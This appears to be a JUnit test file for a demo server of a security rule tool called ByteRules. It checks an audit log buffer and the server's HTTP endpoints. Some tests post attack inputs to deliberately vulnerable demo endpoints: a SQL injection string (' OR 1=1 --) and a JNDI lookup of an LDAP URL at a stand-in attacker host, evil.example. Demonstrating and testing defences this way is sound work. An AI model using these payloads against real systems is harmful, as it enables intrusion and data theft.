package io.byterules.demo;

import io.byterules.bootstrap.AuditEvent;
import io.byterules.demo.audit.AuditLogBuffer;
import io.byterules.demo.bundle.BundleDescriptor;
import io.byterules.demo.bundle.BundleManager;
import io.byterules.demo.web.DemoServer;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.io.PrintStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.time.Instant;
import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

class DemoServerAndServicesTest {

    @TempDir
    Path tempDir;

    @Test
    void auditLogBufferMaintainsBoundedNewestFirstEntries() {
        ByteArrayOutputStream errCapture = new ByteArrayOutputStream();
        AuditLogBuffer buffer = new AuditLogBuffer(3, new PrintStream(errCapture));
        buffer.audit("first");
        buffer.audit("second");
        buffer.audit("third");
        buffer.audit("fourth");

        assertEquals(3, buffer.size());
        List<String> entries = buffer.getRecentEntries();
        assertTrue(entries.get(0).endsWith("fourth"));
        assertTrue(entries.get(1).endsWith("third"));
        assertTrue(entries.get(2).endsWith("second"));

        buffer.clear();
        assertEquals(0, buffer.size());

        buffer.audit(new AuditEvent(
                Instant.parse("2026-01-01T00:00:00Z"),
                "b1",
                "r1",
                "AUDIT",
                "sig",
                "alice",
                "event-msg"));
        List<String> eventEntries = buffer.getRecentEntries();
        assertEquals(1, eventEntries.size());
        assertTrue(eventEntries.get(0).startsWith("[ByteRules][AUDIT]["));
    }

    @Test
    void demoServerServesDashboardAssetsAndEndpoints() throws Exception {
        DemoTestResources.copyTo(
                "fixtures/bundles/demo-bundle/bundle.toml",
                tempDir.resolve("demo-bundle").resolve("bundle.toml"));

        BundleManager manager = new BundleManager(tempDir);
        AuditLogBuffer buffer = new AuditLogBuffer(20, new PrintStream(new ByteArrayOutputStream()));

        try (DemoServer server = new DemoServer(0, manager, buffer)) {
            server.start();
            assertTrue(server.getAddress().getAddress().isLoopbackAddress());
            String baseUrl = "http://127.0.0.1:" + server.getPort();

            HttpResponse dashboard = get(baseUrl + "/");
            assertEquals(200, dashboard.status);
            assertTrue(dashboard.body.contains("ByteRules Interactive Demo"));
            assertTrue(dashboard.body.contains("/static/demo.css"));
            assertTrue(dashboard.body.contains("hx-vals='{\"username\":\"&#39; OR 1=1 --\"}'"));
            assertFalse(dashboard.body.contains("hx-vals='{\"username\":\"' "));
            assertFalse(dashboard.body.contains("/api/agent/reload"));

            HttpResponse htmx = get(baseUrl + "/static/htmx.min.js");
            assertEquals(200, htmx.status);
            assertTrue(htmx.body.length() > 1000);

            HttpResponse css = get(baseUrl + "/static/demo.css");
            assertEquals(200, css.status);
            assertTrue(css.body.contains(".topbar"));

            HttpResponse statusPartial = get(baseUrl + "/partials/status");
            assertEquals(200, statusPartial.status);
            assertTrue(statusPartial.body.contains("Test Bundle"));
            assertTrue(statusPartial.body.contains("Evaluations"));
            assertTrue(statusPartial.body.contains("Audits"));
            assertTrue(statusPartial.body.contains("Blocked"));
            assertTrue(statusPartial.body.contains("Injected"));
            assertTrue(statusPartial.body.contains("Rule Errors"));
            assertFalse(statusPartial.body.contains("/api/agent/reload"));

            HttpResponse removedReloadRoute = get(baseUrl + "/api/agent/reload");
            assertEquals(404, removedReloadRoute.status);

            HttpResponse auditPartial = get(baseUrl + "/partials/audit");
            assertEquals(200, auditPartial.status);
            assertTrue(auditPartial.body.contains("Live Audit Feed"));

            HttpResponse sqlResp = post(baseUrl + "/api/sql", "username=alice");
            assertEquals(200, sqlResp.status);
            assertTrue(sqlResp.body.contains("Alice Mercer"));

            HttpResponse sqliResp = post(baseUrl + "/api/sql", "username=%27+OR+1%3D1+--");
            assertEquals(200, sqliResp.status);
            assertTrue(sqliResp.body.contains("Bob Vance"));

            HttpResponse jndiResp = post(baseUrl + "/api/jndi", "name=java%3Acomp%2Fenv%2Fdemo");
            assertEquals(200, jndiResp.status);
            assertTrue(jndiResp.body.contains("DemoDataSource"));

            HttpResponse remoteJndiResp = post(baseUrl + "/api/jndi", "name=ldap%3A%2F%2Fevil.example%2Fa");
            assertEquals(200, remoteJndiResp.status);
            assertTrue(remoteJndiResp.body.contains("SimulatedRemoteReference"));

            HttpResponse transferResp = post(baseUrl + "/api/transfer", "principal=alice%3AUSER&amount=500&recipient=acme");
            assertEquals(200, transferResp.status);
            assertTrue(transferResp.body.contains("Transferred"));

            HttpResponse customerResp = post(baseUrl + "/api/customer", "customerId=cust-1001");
            assertEquals(200, customerResp.status);
            assertTrue(customerResp.body.contains("123-45-6789"));

            HttpResponse testRuleResp = post(baseUrl + "/api/test-rule", "");
            assertEquals(200, testRuleResp.status);
            assertTrue(testRuleResp.body.contains("Gateway healthy"));

            HttpResponse toggleResp = post(baseUrl + "/api/bundles/toggle", "bundle=demo-bundle");
            assertEquals(200, toggleResp.status);
            assertTrue(toggleResp.body.contains("DISABLED"));
            assertTrue(toggleResp.body.contains(".reload"));
            assertTrue(Files.isRegularFile(tempDir.resolve(BundleManager.RELOAD_TRIGGER_FILENAME)));
            List<BundleDescriptor> bundles = manager.listBundles();
            assertEquals(1, bundles.size());
            assertEquals(false, bundles.get(0).isEnabled());
        }
    }

    private static HttpResponse get(String url) throws IOException {
        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
        conn.setRequestMethod("GET");
        return readResponse(conn);
    }

    private static HttpResponse post(String url, String formBody) throws IOException {
        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
        conn.setRequestMethod("POST");
        conn.setDoOutput(true);
        conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");
        byte[] bytes = formBody.getBytes(StandardCharsets.UTF_8);
        try (OutputStream os = conn.getOutputStream()) {
            os.write(bytes);
        }
        return readResponse(conn);
    }

    private static HttpResponse readResponse(HttpURLConnection conn) throws IOException {
        int status = conn.getResponseCode();
        InputStream stream = conn.getErrorStream();
        if (stream == null) {
            stream = conn.getInputStream();
        }
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buf = new byte[1024];
        int read;
        while ((read = stream.read(buf)) != -1) {
            out.write(buf, 0, read);
        }
        stream.close();
        return new HttpResponse(status, new String(out.toByteArray(), StandardCharsets.UTF_8));
    }

    private static final class HttpResponse {
        final int status;
        final String body;

        HttpResponse(int status, String body) {
            this.status = status;
            this.body = body;
        }
    }
}
